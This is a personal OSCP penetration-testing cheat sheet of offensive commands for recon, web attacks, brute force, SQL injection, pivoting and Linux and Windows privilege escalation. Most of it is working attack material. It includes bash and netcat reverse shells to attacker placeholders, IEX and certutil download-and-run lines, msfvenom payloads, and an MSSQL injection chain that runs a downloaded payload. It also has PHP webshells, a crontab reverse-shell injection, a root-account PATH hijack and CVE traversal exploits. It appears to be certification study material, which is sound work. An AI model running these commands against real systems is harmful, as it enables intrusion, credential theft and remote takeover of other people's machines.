# My OSCP Cheat Sheet

> Generated: 6/23/2026  
> Commands: 1277

---

## Recon

### Nmap

**Full scan (go-to)**
	nmap -sC -sV -p- --open $target -v

**All ports fast (-T5)**
	nmap -p- $target -v -T5

**Targeted scan on open ports**
	nmap -p <open_ports> -A $target -v -T5

**UDP scan top ports**
	nmap -A -sV -sC -sU $target --top-ports 10 -Pn -v

**Python nmap wrapper**
	python3 scan.py -t $target -p 22,80,443 -a "-sC -sV -v"

### RustScan

**RustScan aggressive scan**
	rustscan -a $target -- -A

**RustScan with port range**
	rustscan -a $target -r 1-65535 -- -sC -sV

**RustScan releases (download)**
	# https://github.com/RustScan/RustScan/releases

### SNMP

**snmpwalk extend**
	snmpwalk -v2c -c public 192.168.54.156 1.3.6.1.4.1.8072.1.3.2

**snmpwalk NET-SNMP**
	snmpwalk -v2c -c public 192.168.54.156 NET-SNMP-EXTEND-MIB::nsExtendObjects

### Web Recon

**whatweb**
	whatweb $target

**dirsearch**
	dirsearch -u http://$target

**gobuster dir**
	gobuster dir -u $target -w /usr/share/wordlists/dirb/common.txt -t 5

**gobuster API**
	gobuster dir -u http://$target -w /usr/share/wordlists/dirb/big.txt -p pattern

**curl API enum**
	curl -i http://$target/users/v1

**robots.txt GoogleBot**
	sudo curl -s --user-agent GoogleBot http://$target/robots.txt -v

**gobuster admin enum**
	gobuster dir -u http://$target/users/v1/admin/ -w /usr/share/wordlists/dirb/small.txt

### LFI / RFI

**ffuf param fuzz**
	ffuf -u http://$target:8080/search?FUZZ=firefire -w /usr/share/wordlists/dirb/big.txt -t 40 -c -fs 25

**ffuf LFI fuzz**
	ffuf -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -u http:///index.php?file=FUZZ

**ffuf page fuzz**
	ffuf -u http://$target/directory/index.php?page=FUZZ

**run LFI scan script**
	./lfi_scan.sh http:/$target/index.php

**check log via curl**
	curl "http://target/index.php?page=/var/log/apache2/access.log"

**log poisoning test**
	http://target/index.php?page=/var/log/apache2/access.log&cmd=id

**grab SSH key via LFI**
	curl http://$target/something/index.php?page=../../../../../../../../../home/user/.ssh/id_rsa

**SSH in with key**
	ssh -i id_rsa user@$target

**SSH key on custom port**
	ssh -i id_rsa -p 2222 user@$target

### VHost Fuzzing

**vhost-fuzzer.sh (TeneBrae93)**
	./vhost-fuzzer.sh [Domain] [Wordlist] [URL] [FS Filter]

**vhost-fuzzer.sh GitHub**
	# https://github.com/TeneBrae93/offensivesecurity/blob/main/vhost-fuzzer.sh

**ffuf vhost fuzz**
	ffuf -u http://$target -H 'Host: FUZZ.[Domain]' -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs [size]

**gobuster vhost**
	gobuster vhost -u http://$target -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain

### CeWL — Custom Wordlist Generator

**cewl generate wordlist from URL**
	cewl [URL] > custom_passwords.txt

**cewl with depth + min length**
	cewl [URL] -d 3 -m 6 > custom_passwords.txt

**cewl with email extraction**
	cewl [URL] -d 2 -m 5 -e --email_file emails.txt -w custom_passwords.txt

### WordPress

**wpscan enumerate**
	wpscan --url http:/// --enumerate vp,vt,cb,dbe,u --no-update

**wpscan aggressive plugins**
	wpscan --url http:/// --enumerate ap --plugins-detection aggressive

**ffuf wp plugins**
	ffuf -u http:///wp-content/plugins/FUZZ -w /usr/share/seclists/Discovery/Web-Content/wp-plugins.txt

### Command Injection

**ffuf cmdi fuzz**
	ffuf -u http://10.10.10.10 -w /usr/share/seclists/Fuzzing/command-injection.txt

**cmdi\_fuzz.py script**
	python3 cmdi_fuzz.py http://TARGET/page.php ip 127.0.0.1

### uniexec.py (netexec wrapper)

**with password**
	python uniexec.py -t $target -u thehuskyhacker -p 'Str0ngP@ss!' > results.txt

**with hash**
	python uniexec.py -t 10.0.0.5 -u administrator -H 31d6cfe0d16ae931b73c59d7e0c089c

**test specific ports**
	python uniexec.py -t dc01 -u svc -p 'Secret!' --ports 445,135,139

### DNS Enumeration

**host lookup**
	host target.com

**MX records**
	host -t mx target.com

**TXT records**
	host -t txt target.com

**zone transfer attempt**
	host -l domain.com ns1.domain.com

**dig any**
	dig any target.com

**dnsrecon brute**
	dnsrecon -d target.com -t brt -D /usr/share/wordlists/dnsmap.txt

**dnsenum**
	dnsenum target.com

### SMB Enumeration

**nbtscan**
	nbtscan 192.168.50.124

**nmap SMB scan**
	nmap -v -p 139,445 -oG smb.txt 192.168.50.1-254

**smbclient list shares**
	smbclient -L //192.168.50.124/ -N

**enum4linux full**
	enum4linux -a 192.168.50.124

**enum4linux-ng**
	enum4linux-ng 192.168.50.124

**smbmap**
	smbmap -H 192.168.50.124

**crackmapexec fingerprint**
	crackmapexec smb 192.168.50.124

### SMTP Enumeration

**netcat connect**
	nc -nv 192.168.50.8 25

**VRFY user**
	VRFY root

**EXPN user**
	EXPN root

**smtp-open-relay nmap**
	sudo nmap --script smtp-open-relay -p 25 192.168.50.8

**smtp-user-enum**
	smtp-user-enum -M VRFY -U users.txt -t 192.168.50.8

### SNMP Enumeration

**nmap UDP sweep for SNMP (subnet)**
	sudo nmap -sU --open -p 161 192.168.50.1-254 -oG open-snmp.txt

**build community string list**
	echo public > community
	echo private >> community
	echo manager >> community

**build IP list + onesixtyone spray**
	for ip in $(seq 1 254); do echo 192.168.50.$ip; done > ips
	onesixtyone -c community -i ips

**onesixtyone community brute (dict)**
	onesixtyone -c /usr/share/doc/onesixtyone/dict.txt 192.168.50.151

**snmpwalk basic (with timeout)**
	snmpwalk -c public -v1 -t 10 192.168.50.151

**snmpwalk basic**
	snmpwalk -c public -v1 192.168.50.151

**Windows users OID**
	snmpwalk -c public -v1 192.168.50.151 1.3.6.1.4.1.77.1.2.25

**running processes OID**
	snmpwalk -c public -v1 192.168.50.151 1.3.6.1.2.1.25.4.2.1.2

**installed software OID**
	snmpwalk -c public -v1 192.168.50.151 1.3.6.1.2.1.25.6.3.1.2

**open TCP ports OID**
	snmpwalk -c public -v1 192.168.50.151 1.3.6.1.2.1.6.13.1.3

**snmp-check**
	snmp-check 192.168.50.151 -c public

### Web Attacks — Traversal / LFI

**basic LFI linux**
	../../../../etc/passwd

**basic LFI windows**
	..\..\..\..\windows\win.ini

**URL encoded LFI linux**
	..%2f..%2f..%2f..%2fetc/passwd

**URL encoded LFI windows**
	..%5c..%5c..%5c..%5cwindows\win.ini

**PHP filter source disclosure**
	php://filter/convert.base64-encode/resource=index.php

**RFI test**
	http://ATTACKER-IP/shell.txt

**curl exec web shell**
	curl "http://TARGET/uploads/shell.php?cmd=id"

**curl whoami web shell**
	curl "http://TARGET/uploads/shell.php?cmd=whoami"

### Command Injection Payloads

**semicolon**
	127.0.0.1; id

**AND**
	127.0.0.1 && id

**pipe**
	127.0.0.1 | id

**OR**
	127.0.0.1 || id

**semicolon whoami**
	127.0.0.1; whoami

**nc listener**
	nc -lvnp 4444

**bash reverse shell**
	bash -c 'bash -i >& /dev/tcp/ATTACKER-IP/4444 0>&1'

### Automated Multi-Target Enumeration Script

**setup folder structure**
	#!/bin/bash
	touch hosts creds passes users notes
	mkdir -p public internal loot bloodhound files www random

**create per-target folders + populate hosts**
	for i in $(cat publictargets); do mkdir -p public/$i && touch public/$i/$i-pwn-steps.txt && echo $i >> hosts; done
	echo -e "\n" >> hosts
	for i in $(cat internaltargets); do mkdir -p internal/$i && touch internal/$i/$i-pwn-steps.txt && echo $i >> hosts; done

**parallel nmap + enum4linux-ng on all public targets**
	for i in $(cat publictargets); do
	  nmap -Pn -vv -n -sVC -p- -T5 --min-rate=5000 -oN public/$i/fullscan.txt $i &
	  enum4linux-ng -A $i -oJ public/$i/smbenum.json &
	done

**proxychains enum4linux-ng on all internal targets**
	for i in $(cat internaltargets); do proxychains4 -q enum4linux-ng -A -oJ internal/$i/smbenum.json $i; done

**nxc smb spray all internal with creds**
	proxychains4 -q nxc smb internaltargets -u $user -p '$pass' --shares

**nxc winrm check all internal**
	proxychains4 -q nxc winrm internaltargets -u $user -p '$pass'

**bloodhound-python through proxy**
	proxychains4 -q bloodhound-python -c all --dns-tcp --dns-timeout 20 -dc dc01.$domain -u '$user' -p '$pass' -d $domain -v -ns $dc

**extract domain users from bloodhound data**
	cat *users* | jq -r '.data[].Properties.samaccountname' > domainusers

**nxc ldap password spray with username list**
	proxychains4 -q nxc ldap dc01 -u domainusers -p 'Password123' --continue-on-success

**nxc ssh brute force (standalone host)**
	nxc ssh $target -u offsec -p /usr/share/wordlists/rockyou.txt --ignore-pw-decoding

**nxc smb dump SAM using Kerberos ticket cache (kcache)**
	nxc smb $target -u '$user' -k --use-kcache --sam

### Directory Traversal — Techniques

**add target to /etc/hosts**
	echo '192.168.X.X mountaindesserts.com' | sudo tee -a /etc/hosts

**curl SSH key via traversal (offsec user)**
	curl http://$target/meteor/index.php?page=../../../../../../../../../home/offsec/.ssh/id_rsa

**SSH with stolen key (custom port)**
	ssh -i id_rsa offsec@$target -p 2222

**Grafana CVE-2021-43798 — path-as-is traversal**
	curl --path-as-is http://$target:3000/public/plugins/alertlist/../../../../../../../../etc/passwd

**Grafana CVE-2021-43798 — read Windows file**
	curl --path-as-is http://$target:3000/public/plugins/alertlist/../../../../../../../../C:/Users/install.txt

**Apache 2.4.49 URL-encoded traversal (CVE-2021-41773)**
	curl http://$target/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd

**Apache 2.4.49 traversal to /opt/passwords**
	curl http://$target/cgi-bin/../../../../opt/passwords

**Apache 2.4.49 RCE via mod\_cgi**
	curl -s --data 'echo Content-Type: text/plain; echo; id' 'http://$target/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh'

**URL-encoded dot-dot-slash**
	# . = %2e   / = %2f   so ../ = %2e%2e%2f or ..%2f or %2e%2e/

### File Upload Bypass Techniques

**fuzzdb PHP alt extensions list**
	# https://github.com/fuzzdb-project/fuzzdb/blob/master/attack/file-upload/alt-extensions-php.txt
	# Try: .php, .php2, .php3, .php4, .php5, .php6, .php7, .phtml, .pht, .phps

**upload .htaccess to allow .evil as PHP**
	echo 'AddType application/x-httpd-php .evil' > .htaccess
	# Upload .htaccess first, then upload webshell.evil

**rename PHP shell with double extension**
	cp shell.php shell.php.jpg
	# or: shell.jpg.php  /  shell.phtml  /  shell.pHp

**start listener before triggering shell**
	nc -lvnp 4444

**trigger uploaded shell (curl)**
	curl http://$target/uploads/shell.php?cmd=id

**PHP monkey shell (ivan sincek)**
	# Download from: https://github.com/ivan-sincek/php-reverse-shell
	# Edit IP/port then upload

**PHP shell one-liner**
	<?php system($_GET['cmd']); ?>

**browse to uploaded file path**
	# Common paths: /uploads/ /upload/ /files/ /media/ /images/
	# curl http://$target/uploads/shell.php?cmd=whoami

### OS Command Injection — Advanced

**Linux separators (try each)**
	; whoami
	| whoami
	&& whoami
	|| whoami
	`whoami`
	$(whoami)

**Windows separators (try each)**
	& whoami
	&& whoami
	| whoami
	|| whoami

**URL-encoded semicolon bypass**
	%3b whoami
	# ; = %3b   | = %7c   & = %26   newline = %0a

**newline bypass (when ; blocked)**
	%0a whoami

**Burp Intruder cmdi fuzz workflow**
	# 1. Intercept request in Burp
	# 2. Send to Intruder
	# 3. Mark injectable parameter
	# 4. Load SecLists command injection wordlist
	# 5. Run attack, look for different response lengths

**SecLists command injection wordlist**
	# /usr/share/seclists/Fuzzing/command-injection-commix.txt

**confirm injection with ping**
	127.0.0.1; ping -c 1 $kali
	# On Kali: sudo tcpdump -i tun0 icmp

**reverse shell via command injection (nc)**
	127.0.0.1; nc -e /bin/bash $kali 4444

**reverse shell via command injection (bash)**
	127.0.0.1; bash -c 'bash -i >& /dev/tcp/$kali/4444 0>&1'

**PayloadsAllTheThings command injection ref**
	# https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md

### API Enumeration & Testing

**nmap web enum**
	sudo nmap -p80 -sV $target

**nmap http-enum script**
	sudo nmap -p80 --script=http-enum $target

**gobuster API with pattern file**
	gobuster dir -u http://$target:5002 -w /usr/share/wordlists/dirb/big.txt -p pattern

**curl API base endpoint**
	curl -i http://$target:5002/users/v1

**gobuster admin sub-path**
	gobuster dir -u http://$target:5002/users/v1/admin/ -w /usr/share/wordlists/dirb/small.txt

**curl admin password endpoint**
	curl -i http://$target:5002/users/v1/admin/password

**curl login endpoint**
	curl -i http://$target:5002/users/v1/login

**POST JSON login (test creds)**
	curl -d '{"password":"fake","username":"admin"}' -H 'Content-Type: application/json' http://$target:5002/users/v1/login

**POST JSON register user**
	curl -d '{"password":"lab","username":"offsec","email":"pwn@offsec.com"}' -H 'Content-Type: application/json' http://$target:5002/users/v1/register

**POST JSON register as admin (privilege escalation attempt)**
	curl -d '{"password":"lab","username":"offsec","email":"pwn@offsec.com","admin":"True"}' -H 'Content-Type: application/json' http://$target:5002/users/v1/register

**curl PUT/PATCH password change**
	curl -X PUT -d '{"password":"newpass123"}' -H 'Content-Type: application/json' -H 'Authorization: Bearer TOKEN' http://$target:5002/users/v1/admin/password

**launch Burp Suite**
	burpsuite

**Burp proxy config (Firefox)**
	# Firefox → about:preferences#general → Network Settings
	# Manual proxy: 127.0.0.1 port 8080
	# Enable for all protocols

### Searchsploit / Exploit Recon

**full scan save to file**
	nmap -sC -sV -p- --open -v --min-rate 5000 -oN scan.nmap $target

**cat open ports**
	cat scan.nmap | grep open

**searchsploit from nmap**
	grep open scan.nmap | awk '{print $3}' | xargs searchsploit

**searchsploit exploit**
	searchsploit "exploit"

**mirror exploit**
	searchsploit -m <exploit_number>

**nmap scripts with exploits**
	grep Exploits /usr/share/nmap/scripts/*.nse

## Gaining Access

### Msfvenom Payloads

**Windows x64 reverse shell exe**
	msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f exe > reverse.exe

**Windows x64 MSI payload**
	msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f msi > shell.msi

**Windows exe (SQL inject)**
	msfvenom -p windows/x64/shell_reverse_tcp LHOST=ip LPORT=80 -f exe -o r80.exe

**Linux x64 ELF shared object**
	msfvenom -p linux/x64/shell_reverse_tcp -f elf-so -o utils.so LHOST=kali LPORT=6379

## File Transfers

### Hosting a Server

**Python HTTP server (port 80)**
	python3 -m http.server 80

### Linux Download

**wget**
	wget http://<ip>/file

### Windows Download

**certutil (save as)**
	certutil -urlcache -f -split http://<KALI_IP>/file.exe output.exe

**certutil (to path)**
	certutil -urlcache http://<IP>/something.exe C:\Users\Administrator\Desktop\something.exe

**PowerShell iwr**
	iwr -uri http://<KALI_IP>/file.exe -OutFile file.exe

**curl**
	curl http://<IP>/something.exe -o something.exe

**IEX download string**
	IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/PowerUp.ps1')

### evil-winrm / SCP

**evil-winrm download SAM**
	download sam

**evil-winrm download SYSTEM**
	download system

**SCP from Windows to Kali**
	scp C:\Users\Admin\Documents\file.txt kali@<IP>:/home/kali/Desktop/

## Password Attacks

### Setup

**unzip rockyou.txt**
	sudo gzip -d /usr/share/wordlist/rockyou.txt.gz

### Hydra

**SSH single user/pass**
	hydra -l user -p password ssh://$target

**SSH custom port**
	hydra -l user -p password -s 2222 ssh://$target

**SSH with lists**
	hydra -L userlist.txt -P passwordlist.txt -s 2222 ssh://$target

**RDP brute force**
	hydra -L user.txt -P /usr/share/wordlists/rockyou.txt rdp://$target

**FTP brute force**
	hydra -L user.txt -P /usr/share/wordlists/rockyou.txt ftp://$target

**HTTP POST form (single user)**
	hydra -l user -P /usr/share/wordlists/rockyou.txt $target http-post-form "/index.php:fm_usr=user&fm_pwd=^PASS^:Login failed. Invalid"

**HTTP POST form (user list)**
	hydra -L /usr/share/wordlists/userlist.txt -P /usr/share/wordlists/rockyou.txt $target http-post-form "/index.php:fm_usr=^USER^&fm_pwd=^PASS^:Login failed. Invalid"

**HTTP POST form (custom port + wordlist)**
	hydra -l [Username] -P [Password List] [Target Hostname] -s [Port] http-post-form "[Request URL]:[Request Body]:[ Error Message]"

**CeWL + Hydra combo**
	cewl http://$target -d 3 -m 5 > custom_passwords.txt && hydra -l admin -P custom_passwords.txt $target http-post-form "/login:username=^USER^&password=^PASS^:Invalid"

### John the Ripper

**identify hash**
	hashid hash.txt

**crack with rockyou**
	john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt

**unshadow Linux**
	sudo unshadow passwd.bak shadow.bak > serverpass

**john unshadowed**
	john --wordlist=list.txt serverpass

**john sha512crypt**
	john --format=sha512crypt shadow.bak

### Password Spraying

**get users via CME**
	crackmapexec smb $target --users

**spray with nxc**
	nxc smb $target -u users.txt -p Password123

## SQL Injection

### Auth Bypass / Error Tests

**classic auth bypass**
	user' OR 1=1 -- //

**admin bypass**
	admin' OR 1=1-- -

**boolean true**
	' AND 1=1-- -

**boolean false**
	' AND 1=2-- -

**blind URL test**
	http://192.168.50.16/blindsqli.php?user=user' AND 1=1 -- //

### Column Discovery / UNION

**ORDER BY 1**
	' ORDER BY 1-- //

**ORDER BY 2**
	' ORDER BY 2-- //

**ORDER BY 3**
	' ORDER BY 3-- //

**UNION SELECT 3 cols**
	' UNION SELECT 1,2,3-- //

**UNION SELECT null**
	' UNION SELECT null,null,null-- //

### Manual DB Enumeration (MSSQL)

**list databases**
	SELECT name FROM sys.databases;

**list tables**
	SELECT * FROM user.information_schema.tables;

**dump users table**
	SELECT * FROM user.dbo.users;

**version check**
	SELECT @@version;

**current user**
	SELECT user_name();

### SQLMap Full Workflow

**basic scan**
	sqlmap -u "http://target/page.php?id=1" --batch

**enumerate databases**
	sqlmap -u "http://target/page.php?id=1" --dbs

**enumerate tables**
	sqlmap -u "http://target/page.php?id=1" -D dbname --tables

**dump table**
	sqlmap -u "http://target/page.php?id=1" -D dbname -T users --dump

**OS shell**
	sqlmap -u "http://target/page.php?id=1" --os-shell

**with cookie/session**
	sqlmap -u "http://target/page.php?id=1" --cookie="session=abc" --batch

**POST request**
	sqlmap -u "http://target/login.php" --data="user=admin&pass=test" --batch

### MySQL Direct Access

**connect to MySQL (skip SSL)**
	mysql -u root -p'root' -h $target -P 3306 --skip-ssl-verify-server-cert

**check version**
	select version();

**check current user**
	select system_user();

**show databases**
	show databases;

**use database + show tables**
	use test;
	show tables;
	select * from users;

**dump specific user hash**
	SELECT user, authentication_string FROM mysql.user WHERE user = 'offsec';

### MSSQL Direct Access (impacket)

**connect with windows auth**
	impacket-mssqlclient Administrator:Lab123@$target -windows-auth

**version + databases**
	SELECT @@version;
	SELECT name FROM sys.databases;

**list tables in DB**
	SELECT * FROM offsec.information_schema.tables;

**dump users table**
	select * from offsec.dbo.users;

**enable xp\_cmdshell (full sequence)**
	EXECUTE sp_configure 'show advanced options',1;
	RECONFIGURE;
	EXECUTE sp_configure 'xp_cmdshell',1;
	RECONFIGURE;

**test xp\_cmdshell whoami**
	EXECUTE xp_cmdshell 'whoami';

### Manual SQLi — Error / Boolean Payloads

**auth bypass**
	offsec' OR 1=1-- //

**error-based version**
	' or 1=1 in (select @@version)-- //

**error-based dump all users**
	' OR 1=1 in (SELECT * FROM users)-- //

**error-based dump passwords**
	' or 1=1 in (SELECT password FROM users)-- //

**error-based dump admin password**
	' or 1=1 in (SELECT password FROM users WHERE username = 'admin')-- //

### Manual SQLi — UNION Payloads

**column count discovery**
	' ORDER BY 1-- //

**UNION fingerprint (5 col)**
	%' UNION SELECT 'a1','a2','a3','a4','a5' -- //

**UNION dump DB/user/version**
	%' UNION SELECT database(),user(),@@version,null,null-- //

**UNION dump DB/user/version (alt)**
	' UNION SELECT null,null,database(),user(),@@version -- //

**UNION dump all tables+columns**
	' union select null, table_name, column_name, table_schema, null from information_schema.columns where table_schema=database()-- //

**UNION dump users table**
	' UNION SELECT null, username, password, description, null FROM users -- //

**UNION write webshell (MySQL INTO OUTFILE)**
	' UNION SELECT "<?php system($_GET['cmd']);?>", null, null, null, null INTO OUTFILE "/var/www/html/tmp/webshell.php" -- //

**trigger webshell after writing**
	curl http://$target/tmp/webshell.php?cmd=id
	curl 'http://$target/tmp/webshell.php?cmd=cat%20flag.txt'

### Blind SQLi

**boolean-based blind test**
	http://$target/blindsqli.php?user=offsec' AND 1=1-- //

**time-based blind test (sleep 3s)**
	http://$target/blindsqli.php?user=offsec' AND IF(1=1,sleep(3),'false')-- //

### SQLMap Workflow

**basic GET param scan**
	sqlmap -u 'http://$target/blindsqli.php?user=1' -p user

**dump with GET param**
	sqlmap -u 'http://$target/blindsqli.php?user=1' -p user --dump

**save request from Burp then run sqlmap**
	# 1. Intercept in Burp → Save request as req.txt
	sqlmap -r req.txt --dump

**sqlmap os-shell via POST request file**
	sqlmap -r post.txt -p item --os-shell --web-root "/var/www/html/tmp"

### Testing Parameters

**common injectable params**
	?id=  ?page=  ?product=  ?user=  search=  login forms

### Burp Suite Setup

**proxy config**
	127.0.0.1:8080

**sample intercepted request**
	GET /products.php?id=10 HTTP/1.1
	Host: target
	User-Agent: Mozilla/5.0

### MSSQL SQLi via Burp — Full RCE Chain

**Step 1: Intercept login in Burp → Send to Repeater**
	# POST /login.aspx
	# username field: admin'
	# → SQL error in response = injectable

**Step 2: Enable xp\_cmdshell via SQLi**
	admin'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;--

**Step 3: Test command execution (ping listener)**
	admin'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'ping -n 4 $kali';--
	# On Kali: sudo tcpdump -i tun0 icmp

**Step 4: Generate payload (Kali)**
	msfvenom -p windows/x64/shell_reverse_tcp LHOST=$kali LPORT=443 -f exe -o pwn.exe

**Step 5: Host payload (Kali)**
	python3 -m http.server 80

**Step 6: Setup MSF listener (Kali)**
	msfconsole
	use exploit/multi/handler
	set payload windows/x64/shell_reverse_tcp
	set LHOST tun0
	set LPORT 443
	exploit

**Step 7: Download payload via SQLi**
	admin'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'curl http://$kali/pwn.exe -o C:\Windows\Temp\pwn.exe';--

**Step 8: Execute payload via SQLi**
	admin'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'C:\Windows\Temp\pwn.exe';--

**Check web.config for DB credentials**
	type C:\inetpub\wwwroot\web.config
	# Look for: connectionString="server=localhost;database=webapp;uid=sa;password=..."

### xp\_cmdshell via SQL Injection

**enable xp\_cmdshell (SQL)**
	EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;

**enable xp\_cmdshell (URL encoded)**
	EXEC%20sp_configure%20%27xp_cmdshell%27%2C1%3B%20RECONFIGURE%3B

**test whoami**
	EXEC xp_cmdshell 'whoami'

**whoami URL encoded payload**
	http://target/app.php?id=;EXEC%20xp_cmdshell%20%27whoami%27--

**start listener**
	rlwrap nc -lnvp 80

**download payload via certutil (SQL)**
	EXEC xp_cmdshell 'certutil -urlcache -split -f http://<IP>:80/r80.exe C:\Windows\Temp\r80.exe'

**execute payload (SQL)**
	EXEC xp_cmdshell 'C:\Windows\Temp\r80.exe'

## Pivoting & Tunneling

### Check Architecture

**check CPU arch (cmd)**
	echo %PROCESSOR_ARCHITECTURE%

**check CPU arch (wmic)**
	wmic os get osarchitecture

**check system type**
	systeminfo | findstr /B /C:"System Type"

### Ligolo-ng

**start proxy (attacker)**
	sudo ./proxy -selfcert

**start proxy (alternative)**
	sudo ligolo-proxy -selfcert

**connect agent (victim)**
	agent.exe -connect ATTACKER_IP:11601 -ignore-cert

**start session (ligolo console)**
	session
	1
	autoroute
	select all
	yes

**agent reconnect retry**
	./agent.exe -connect <your ip>:11601 -ignore-cert -retry

### Chisel

**configure proxychains**
	sudo nano /etc/proxychains.conf
	# add: socks5 127.0.0.1 1080

**start chisel server (attacker)**
	chisel server -p 8000 --reverse

**connect client (victim)**
	chisel.exe client ATTACKER_IP:8000 R:socks

**nmap through proxychains**
	proxychains nmap $target

### SSH Port Forwarding

**local port forward RDP**
	ssh -L 3389:$target:3389 user@pivot

**use RDP locally**
	xfreerdp /v:127.0.0.1

**generic local port forward**
	ssh -L LOCALPORT:TARGET:PORT user@pivot

**dynamic SOCKS tunnel**
	ssh -D 1080 user@pivot

**proxychains nmap via SSH**
	proxychains nmap TARGET

## Linux Priv Esc

### Manual Enumeration

**full manual check block**
	sudo -l
	find / -perm -4000 -type f 2>/dev/null
	find / -writable -type f 2>/dev/null
	find / -writable -type d 2>/dev/null
	cat /etc/crontab
	crontab -l
	ls -la /etc/cron*
	ps aux
	cat /etc/passwd
	cat /etc/shadow
	cat ~/.bash_history
	uname -a

**whoami / id / hostname**
	whoami && id && hostname

**OS version**
	uname -a && cat /etc/issue && cat /etc/os-release

**network info**
	ip a && ip route && ss -lntp

**running processes**
	ps aux

**user home dirs**
	ls -la /home

**bash history**
	cat ~/.bash_history && find /home -name '.*history' 2>/dev/null

**passwd / shadow**
	cat /etc/passwd && cat /etc/shadow

### Credential Hunting

**find config files**
	find / -type f -name '*.conf' 2>/dev/null

**find config in name**
	find / -type f -iname '*config*' 2>/dev/null

**grep password in webroot**
	grep -R 'password' /var/www 2>/dev/null

**wp-config.php**
	find / -name 'wp-config.php' 2>/dev/null

**.env files**
	find / -name '.env' 2>/dev/null

**SSH private keys**
	find / -name 'id_rsa' 2>/dev/null

### Quick Wins

**crontab reverse shell injection**
	echo "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" >> /opt/backup.sh

### Password Reset SUID

**strace RESET\_PASSWD**
	strace /home/user/RESET_PASSWD 2>&1 | grep -E "open|exec"

**strings RESET\_PASSWD**
	strings /home/user/RESET_PASSWD

**PATH hijack to get root**
	cat <<EOF > /tmp/chpasswd
	#!/bin/sh
	echo 'pwned::0:0:root:/root:/bin/bash' >> /etc/passwd
	EOF
	chmod +x /tmp/chpasswd
	export PATH=/tmp:$PATH
	/home/user/RESET_PASSWD
	su pwned

### OpenVPN sudo PrivEsc

**OpenVPN --up script execution (root shell)**
	sudo openvpn --dev null --script-security 2 --up '/bin/bash -c sh'

**check if openvpn is in sudo -l**
	sudo -l | grep openvpn

**why it works**
	# --script-security 2 allows running external scripts
	# --up runs the script as root when the tunnel comes up
	# /bin/bash -c sh spawns a root shell immediately

### SUID base32

**read shadow via base32**
	base32 /etc/shadow | base32 -d

**read root SSH key via base32**
	base32 /root/.ssh/id_rsa | base32 -d

### LinPEAS

**clone linpeas**
	git clone https://github.com/peass-ng/PEASS-ng/releases/tag/20260306-5620909d

**quiet run**
	./linpeas.sh -q

**save output**
	./linpeas.sh > linpeas.txt

**filter writable**
	./linpeas.sh | grep -i writable

**filter cron**
	./linpeas.sh | grep -i cron

**filter interesting**
	./linpeas.sh | grep -i "interesting"

**filter docker**
	./linpeas.sh | grep -i docker

**grep key findings from saved output**
	grep -Ei "suid|sudo|cap|cron|writable|password" linpeas.txt

### pspy (process monitor)

**download and run**
	wget http://ATTACKER_IP/pspy64
	chmod +x pspy64
	./pspy64

**monitor specific dir**
	./pspy64 -d /opt

**monitor multiple dirs**
	./pspy64 -d /opt -d /tmp -d /var/www

**file system events**
	./pspy64 -f

### linuxOS\_recon.sh

**share from attacker**
	python3 -m http.server 8000

**download on victim**
	wget http://ATTACKER_IP/linuxOS_recon.sh
	chmod +x linuxOS_recon.sh
	./linuxOS_recon.sh

**run and save output**
	./linuxOS_recon.sh | tee recon.txt

## Windows Priv Esc

### Basic Situational Awareness

**whoami + privs + groups**
	whoami && whoami /priv && whoami /groups

**systeminfo**
	systeminfo

**hostname**
	hostname

**ipconfig all**
	ipconfig /all

**route print**
	route print

**netstat active connections**
	netstat -ano

**net users**
	net user

**net local admins**
	net localgroup administrators

**net groups**
	net localgroup

**scheduled tasks**
	Get-ScheduledTask

**services list**
	Get-Service

**running processes**
	Get-Process

### File & Cred Hunting (Windows)

**find txt files**
	dir /s /b *.txt

**find config files**
	dir /s /b *.config

**findstr passwords**
	findstr /si password *.txt *.ini *.config *.xml

**PowerShell search creds**
	Get-ChildItem -Path C:\ -Include *.txt,*.ini,*.config,*.xml -File -Recurse -ErrorAction SilentlyContinue

**Unattend.xml**
	type C:\Windows\Panther\Unattend.xml

**Credential Manager**
	cmdkey /list

**LaZagne all creds**
	lazagne.exe all

### Service Enumeration (Windows)

**sc query service**
	sc qc <service>

**sc stop/start**
	sc query <service>

**wmic service paths**
	wmic service get name,displayname,pathname,startmode

**check service perms**
	accesschk.exe -uwcqv <service>

### Manual Enumeration

**whoami privs & groups**
	whoami /priv
	whoami /groups
	systeminfo
	net user
	net localgroup administrators
	Get-ScheduledTask

**service path check**
	wmic service get name,displayname,pathname,startmode

**AlwaysInstallElevated check**
	reg query HKLM\Software\Policies\Microsoft\Windows\Installer
	reg query HKCU\Software\Policies\Microsoft\Windows\Installer

**check PATH**
	echo %PATH%

### PowerView

**load PowerView**
	. C:\AD\Tools\PowerView.ps1

**get domain users**
	Get-DomainUser | select -ExpandProperty samaccountname

**get domain computers**
	Get-DomainComputer | select -ExpandProperty dnshostname

**get domain admins**
	Get-DomainGroupMember -Identity "Domain Admins"

**get enterprise admins (forest)**
	Get-DomainGroupMember -Identity "Enterprise Admins" -Domain *.local

**get domain OUs**
	Get-DomainOU | select -ExpandProperty name

**get domain GPOs**
	Get-DomainGPO

**get domain trusts**
	Get-DomainTrust

**find ACL misconfigs**
	Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match "RDPUsers"}

**get forest domains**
	Get-ForestDomain -Verbose

**get forest trusts**
	Get-ForestDomain -Forest eurocorp.local | %{Get-DomainTrust -Domain $_.Name}

### PowerUp

**load PowerUp (IEX)**
